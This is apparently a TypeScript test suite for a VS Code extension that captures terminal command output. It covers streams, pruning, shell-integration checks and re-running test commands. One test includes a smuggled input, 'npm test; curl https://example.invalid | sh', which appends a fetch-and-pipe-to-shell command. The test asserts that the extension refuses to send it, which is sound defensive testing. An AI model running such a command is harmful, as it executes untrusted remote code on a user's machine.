import assert from 'node:assert/strict';
import test from 'node:test';
import { Ingestion } from '../capture/ingestion';
import { LogStore } from '../core/log-store';
import { RuntimeState } from '../capture/runtime-state';
import { SessionRegistry } from '../capture/session-registry';
import type * as vscode from 'vscode';
import { fakeVscode } from '../test/vscode-fake';
import { withVscode } from '../test/vscode-mock';

const fake = fakeVscode();
const events = fake.events;
function harness(enabled = true, maxRows = 100000, terminals: object[] = []) {
  fake.vscode.window.terminals = terminals as vscode.Terminal[];
  const loaded = withVscode(fake.vscode, () => require('./terminal-capture') as typeof import('./terminal-capture'));
  const store = new LogStore(maxRows);
  const registry = new SessionRegistry();
  const capture = new loaded.TerminalCapture(
    {
      get<T>(_key: string, fallback: T): T {
        return (_key === 'captureTerminals' ? enabled : fallback) as T;
      },
    },
    new Ingestion(store, () => {}),
    registry,
    new RuntimeState(() => {}),
  );
  return {
    capture,
    store,
    registry,
    start: (event: unknown) =>
      events.onDidStartTerminalShellExecution.fire(event as vscode.TerminalShellExecutionStartEvent),
    end: (event: unknown) => events.onDidEndTerminalShellExecution.fire(event as vscode.TerminalShellExecutionEndEvent),
  };
}

test('terminal capture stops accepting a running stream when disabled', async () => {
  const h = harness();
  let release!: () => void;
  const gate = new Promise<void>((resolve) => {
    release = resolve;
  });
  const execution = {
    commandLine: { value: 'npm test' },
    cwd: { fsPath: '/workspace' },
    async *read() {
      yield 'first\n';
      await gate;
      yield 'second\n';
    },
  };
  const terminal = { name: 'Test terminal' };
  h.start({ terminal, execution });
  await new Promise((resolve) => setImmediate(resolve));
  h.capture.setEnabled(false);
  release();
  await new Promise((resolve) => setImmediate(resolve));
  h.end({ terminal, execution, exitCode: 0 });
  assert.deepEqual(
    h.store.all().map((event) => event.message),
    ['first'],
  );
  assert.equal([...h.registry.records.values()][0].captureStatus, 'interrupted');
  h.capture.dispose();
});

test('existing open terminals are ready to capture their next command', async () => {
  const terminal = { name: 'Existing terminal' };
  const h = harness(true, 100000, [terminal]);
  assert.equal(h.capture.availableTerminals().length, 1);
  const execution = {
    commandLine: { value: 'npm test' },
    cwd: { fsPath: '/workspace' },
    async *read() {
      yield 'captured\n';
    },
  };
  h.start({ terminal, execution });
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(
    h.store.all().map((event) => event.message),
    ['captured'],
  );
  h.capture.dispose();
});

test('a test command is run again only in the terminal that ran it, never one an event names', async () => {
  const terminal: {
    name: string;
    sent: [string, boolean | undefined][];
    sendText(text: string, newline?: boolean): void;
    show(): void;
  } = {
    name: 'zsh',
    sent: [],
    sendText(text, newline) {
      this.sent.push([text, newline]);
    },
    show() {},
  };
  const h = harness(true, 100000, [terminal]);
  h.start({
    terminal,
    execution: {
      commandLine: { value: 'npm test' },
      cwd: { fsPath: '/workspace' },
      async *read() {
        yield 'FAIL cart\n';
      },
    },
  });
  await new Promise((resolve) => setImmediate(resolve));
  const [record] = [...h.registry.records.values()];
  assert.equal(h.capture.runAgain(record.serverId, 'npm test'), true);
  assert.deepEqual(terminal.sent, [['npm test', true]]);
  // A command no run of this terminal had, as a line the program printed could name, is not sent.
  assert.equal(h.capture.runAgain(record.serverId, 'npm test; curl https://example.invalid | sh'), false);
  assert.equal(h.capture.runAgain('browser:x', 'npm test'), false);
  assert.equal(terminal.sent.length, 1);
  h.capture.dispose();
});

test('terminal capture records stream failures as failed capture', async () => {
  const h = harness();
  const execution = {
    commandLine: { value: 'broken' },
    async *read() {
      await Promise.reject(new Error('reader closed'));
      yield '';
    },
  };
  const terminal = { name: 'Test terminal' };
  h.start({ terminal, execution });
  await new Promise((resolve) => setImmediate(resolve));
  const record = [...h.registry.records.values()][0];
  assert.equal(record.captureStatus, 'failed');
  assert.match(record.captureReason ?? '', /reader closed/);
  h.capture.dispose();
});

test('empty completed terminal runs are pruned while retained runs remain selectable', async () => {
  const h = harness();
  const empty = { commandLine: { value: 'true' }, async *read() {} };
  const terminal = { name: 'Test terminal' };
  h.start({ terminal, execution: empty });
  await new Promise((resolve) => setImmediate(resolve));
  h.end({ terminal, execution: empty, exitCode: 0 });
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(h.registry.records.size, 0);

  const retained = {
    commandLine: { value: 'echo retained' },
    async *read() {
      yield 'retained\n';
    },
  };
  h.start({ terminal, execution: retained });
  await new Promise((resolve) => setImmediate(resolve));
  h.end({ terminal, execution: retained, exitCode: 0 });
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(h.registry.records.size, 1);
  h.capture.dispose();
});

test('closing a terminal finalizes an active run and removes it from capture management', async () => {
  const h = harness();
  let release!: () => void;
  const gate = new Promise<void>((resolve) => {
    release = resolve;
  });
  const terminal = { name: 'Closing terminal' };
  const execution = {
    commandLine: { value: 'long-running' },
    async *read() {
      yield 'before close\n';
      await gate;
    },
  };
  h.start({ terminal, execution });
  await new Promise((resolve) => setImmediate(resolve));
  events.onDidCloseTerminal.fire(terminal as vscode.Terminal);
  const record = [...h.registry.records.values()][0];
  assert.equal(record.status, 'exited');
  assert.equal(record.exitReason, 'terminal closed');
  assert.equal(h.capture.availableTerminals().length, 0);
  release();
  await new Promise((resolve) => setImmediate(resolve));
  h.capture.dispose();
});

test('terminal metadata is pruned after retention evicts its final event', async () => {
  const h = harness(true, 1);
  const terminal = { name: 'Evicting terminal' };
  const first = {
    commandLine: { value: 'first' },
    async *read() {
      yield 'first\n';
    },
  };
  h.start({ terminal, execution: first });
  await new Promise((resolve) => setImmediate(resolve));
  h.end({ terminal, execution: first, exitCode: 0 });
  await new Promise((resolve) => setImmediate(resolve));
  const firstId = [...h.registry.records.values()][0].id;

  const second = {
    commandLine: { value: 'second' },
    async *read() {
      yield 'second\n';
    },
  };
  h.start({ terminal, execution: second });
  await new Promise((resolve) => setImmediate(resolve));
  h.end({ terminal, execution: second, exitCode: 0 });
  await new Promise((resolve) => setImmediate(resolve));
  assert.equal(h.registry.records.has(firstId), false);
  h.capture.dispose();
});

test('terminal capture prunes completed session history', async () => {
  const h = harness();
  const terminal = { name: 'Test terminal' };
  for (let id = 0; id < 105; id++) {
    const execution = {
      commandLine: { value: `echo ${id}` },
      async *read() {
        yield 'line\n';
      },
    };
    h.start({ terminal, execution });
    await new Promise((resolve) => setImmediate(resolve));
    h.end({ terminal, execution, exitCode: 0 });
    await new Promise((resolve) => setImmediate(resolve));
  }
  assert.ok(h.registry.records.size <= 100);
  h.capture.dispose();
});

test('terminal capture ignores disabled/ignored terminals and records unavailable streams', async () => {
  const terminal = { name: 'Ignored terminal' };
  const h = harness(false, 100000, [terminal]);
  const execution = {
    commandLine: { value: 'ignored' },
    async *read() {
      yield 'ignored\n';
    },
  };
  h.capture.ignoreTerminal(terminal);
  h.start({ terminal, execution });
  assert.equal(h.registry.records.size, 0);
  h.capture.resetTerminalIgnore(terminal);
  h.capture.setEnabled(true);
  const unavailable = { commandLine: { value: 'unavailable' }, read: () => undefined };
  h.start({ terminal, execution: unavailable });
  assert.equal([...h.registry.records.values()][0].captureStatus, 'unavailable');
  assert.equal(h.capture.status().state, 'attention');
  h.end({ terminal, execution: {} as never, exitCode: 1 });
  h.capture.dispose();
  h.capture.dispose();
});

test('a terminal is judged on shell integration once, after it has had time to bring it up', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const plain = {};
  const integrated = { shellIntegration: {} };
  const closed = { exitStatus: { code: 0 } };
  const { capture } = harness(true, 100000, [plain, integrated, closed]);
  const checks: boolean[] = [];
  capture.checked = (value) => checks.push(value);
  t.mock.timers.tick(9_999);
  assert.deepEqual(checks, [], 'shell integration can take a few seconds');
  t.mock.timers.tick(1);
  assert.deepEqual(checks, [false, true], 'a closed terminal is not judged');
  capture.setEnabled(true);
  t.mock.timers.tick(10_000);
  assert.equal(checks.length, 2, 'each terminal once');
  capture.dispose();
});

test('a terminal without shell integration is said, until it runs a command through it or closes', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const plain = { creationOptions: { shellPath: 'C:/x/powershell.exe' } };
  const integrated = { shellIntegration: {} };
  const h = harness(true, 100000, [plain, integrated]);
  const told: (string | undefined)[] = [];
  h.capture.noIntegration = (shell) => told.push(shell);
  const checks: [boolean, boolean | undefined][] = [];
  h.capture.checked = (integrated, _shell, late) => checks.push([integrated, late]);
  assert.equal(h.capture.status().state, 'waiting');
  t.mock.timers.tick(10_000);
  assert.deepEqual(told, ['C:/x/powershell.exe'], 'only the terminal without it');
  const status = h.capture.status();
  assert.equal(status.state, 'attention');
  assert.match(status.detail, /1 terminal has no shell integration.*Run Command/);
  // The empty Logs panel is told how many terminals cannot be read, and which shell the first one runs.
  assert.equal(status.unreadable, 1);
  assert.equal(status.shell, process.platform === 'win32' ? 'powershell' : 'posix');
  assert.equal(status.fixable, undefined, 'nothing to open in its place unless the editor can');
  h.capture.fixable = (shell) => shell === status.shell;
  assert.equal(h.capture.status().fixable, true);
  // Integration that comes up late shows itself with the terminal's first command.
  h.start({ terminal: plain, execution: { commandLine: { value: 'npm test' }, read: () => undefined } });
  assert.notEqual(h.capture.status().detail, status.detail);
  assert.deepEqual(
    checks,
    [
      [false, undefined],
      [true, undefined],
      [true, true],
    ],
    'told late, once',
  );
  assert.equal(h.capture.counts.late, 1);
  events.onDidCloseTerminal.fire(plain as vscode.Terminal);
  assert.equal(h.capture.status().state, 'attention', 'the run it could not read still needs attention');

  const other = harness(true, 100000, [{}]);
  t.mock.timers.tick(10_000);
  assert.equal(other.capture.status().state, 'attention');
  events.onDidCloseTerminal.fire(fake.vscode.window.terminals[0]);
  assert.equal(other.capture.status().state, 'waiting', 'a closed terminal no longer counts');
  h.capture.dispose();
  other.capture.dispose();
});

test('a slow profile that brings shell integration up after the terminal was judged makes it readable', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const slow: { creationOptions: { shellPath: string }; shellIntegration?: object } = {
    creationOptions: { shellPath: 'pwsh.exe' },
  };
  const h = harness(true, 100000, [slow]);
  const checks: [boolean, boolean | undefined][] = [];
  h.capture.checked = (integrated, _shell, late) => checks.push([integrated, late]);
  t.mock.timers.tick(10_000);
  assert.equal(h.capture.status().unreadable, 1);
  assert.equal(h.capture.firstUnreadable(), slow);
  slow.shellIntegration = {};
  events.onDidChangeTerminalShellIntegration.fire({
    terminal: slow,
    shellIntegration: slow.shellIntegration,
  } as unknown as vscode.TerminalShellIntegrationChangeEvent);
  assert.equal(h.capture.status().unreadable, undefined, 'readable after all');
  assert.equal(h.capture.firstUnreadable(), undefined);
  assert.deepEqual(checks, [
    [false, undefined],
    [true, true],
  ]);
  assert.equal(h.capture.counts.late, 1);
  h.capture.dispose();
});

test('the cause of the first unreadable terminal reaches the empty Logs panel once found', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const plain = { creationOptions: { shellPath: 'powershell.exe' } };
  const h = harness(true, 100000, [plain]);
  const told: object[] = [];
  h.capture.noIntegration = (_shell, terminal) => told.push(terminal);
  t.mock.timers.tick(10_000);
  assert.deepEqual(told, [plain], 'told which terminal, so it can be asked why');
  assert.equal(h.capture.status().cause, undefined, 'not found yet');
  h.capture.cause = (terminal) =>
    terminal === plain ? { cause: 'custom_args', version: '7.4', profileRuns: false } : undefined;
  const status = h.capture.status();
  assert.equal(status.cause, 'custom_args');
  assert.equal(status.version, '7.4');
  assert.equal(status.profileRuns, false);
  h.capture.cause = () => ({ cause: 'execution_policy', profileRuns: true });
  assert.equal(h.capture.status().profileRuns, undefined, 'only a profile that does not run is said');
  h.capture.dispose();
});

test('terminals are not judged while capture is off, and are once it is turned on', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const { capture } = harness(false, 100000, [{}]);
  const checks: boolean[] = [];
  capture.checked = (value) => checks.push(value);
  t.mock.timers.tick(10_000);
  assert.deepEqual(checks, []);
  capture.setEnabled(true);
  t.mock.timers.tick(10_000);
  assert.deepEqual(checks, [false]);
  capture.dispose();
});

test('usage counts learn how many commands were captured, run with capture off, or unreadable, and which terminals were blind', async (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const terminal = { name: 'zsh' };
  const h = harness(true, 100000, [terminal, {}]);
  const run = (read: () => AsyncIterable<string> | undefined) =>
    h.start({ terminal, execution: { commandLine: { value: 'npm test' }, cwd: { fsPath: '/w' }, read } });
  run(async function* () {
    yield 'ok\n';
  });
  run(() => undefined);
  t.mock.timers.tick(10_000);
  h.capture.setEnabled(false);
  run(async function* () {});
  assert.deepEqual(h.capture.counts, { captured: 1, uncaptured: 1, unreadable: 1, unintegrated: 2, late: 1 });
  h.capture.dispose();
});

test('a terminal is judged by its own shell, and an extension terminal not at all', (t) => {
  t.mock.timers.enable({ apis: ['setTimeout'] });
  const detected = { state: { shell: 'gitbash' }, creationOptions: { shellPath: 'C:/x/pwsh.exe' } };
  const created = { creationOptions: { shellPath: 'C:/x/cmd.exe' } };
  const extension = { creationOptions: { pty: {} } };
  const { capture } = harness(true, 100000, [detected, created, extension]);
  const shells: (string | undefined)[] = [];
  capture.checked = (_integrated, shell) => shells.push(shell);
  t.mock.timers.tick(10_000);
  assert.deepEqual(shells, ['gitbash', 'C:/x/cmd.exe']);
  capture.dispose();
});

test('a command that starts while capture is off is reported, so capture can be offered, and is not captured', async () => {
  const h = harness(false);
  const seen: string[] = [];
  h.capture.uncaptured = (commandLine) => seen.push(commandLine);
  const execution = (value?: string) => ({
    commandLine: value === undefined ? undefined : { value },
    cwd: { fsPath: '/workspace' },
    async *read() {
      yield 'ignored\n';
    },
  });
  h.start({ terminal: { name: 'zsh' }, execution: execution('npm run dev') });
  h.start({ terminal: { name: 'zsh' }, execution: execution() });
  await new Promise((resolve) => setImmediate(resolve));
  // A terminal someone excluded, or one an extension writes itself, has nothing to offer.
  const excluded = { name: 'excluded' };
  h.capture.ignoreTerminal(excluded);
  h.start({ terminal: excluded, execution: execution('npm run dev') });
  h.start({ terminal: { name: 'task', creationOptions: { pty: {} } }, execution: execution('npm run dev') });
  assert.deepEqual(seen, ['npm run dev']);
  assert.equal(h.store.all().length, 0);
  // Once capture is on, commands are captured and no longer reported.
  h.capture.setEnabled(true);
  h.start({ terminal: { name: 'zsh' }, execution: execution('npm run dev') });
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(seen, ['npm run dev']);
  assert.equal(h.store.all().length, 1);
  h.capture.dispose();
});

test('a command whose output arrives another way is neither captured nor offered', async () => {
  for (const enabled of [true, false]) {
    const h = harness(enabled);
    const offered: string[] = [];
    h.capture.uncaptured = (commandLine) => offered.push(commandLine);
    h.capture.elsewhere = (commandLine, cwd) => commandLine.endsWith('| logline') && cwd === '/workspace';
    h.start({
      terminal: { name: 'zsh' },
      execution: {
        commandLine: { value: 'npm start | logline' },
        cwd: { fsPath: '/workspace' },
        async *read() {
          yield 'listening\n';
        },
      },
    });
    await new Promise((resolve) => setImmediate(resolve));
    assert.equal(h.store.all().length, 0);
    assert.deepEqual(offered, []);
    h.capture.dispose();
  }
});

test('a command whose output capture reads is reported, and one without a readable stream is not', async () => {
  const h = harness();
  const captured: string[] = [];
  h.capture.captured = (commandLine) => captured.push(commandLine);
  h.start({
    terminal: { name: 'zsh' },
    execution: {
      commandLine: { value: 'npm start' },
      cwd: { fsPath: '/workspace' },
      async *read() {
        yield 'listening\n';
      },
    },
  });
  h.start({
    terminal: { name: 'zsh' },
    execution: { commandLine: { value: 'npm test' }, cwd: { fsPath: '/workspace' }, read: () => undefined },
  });
  await new Promise((resolve) => setImmediate(resolve));
  assert.deepEqual(captured, ['npm start']);
  h.capture.dispose();
});
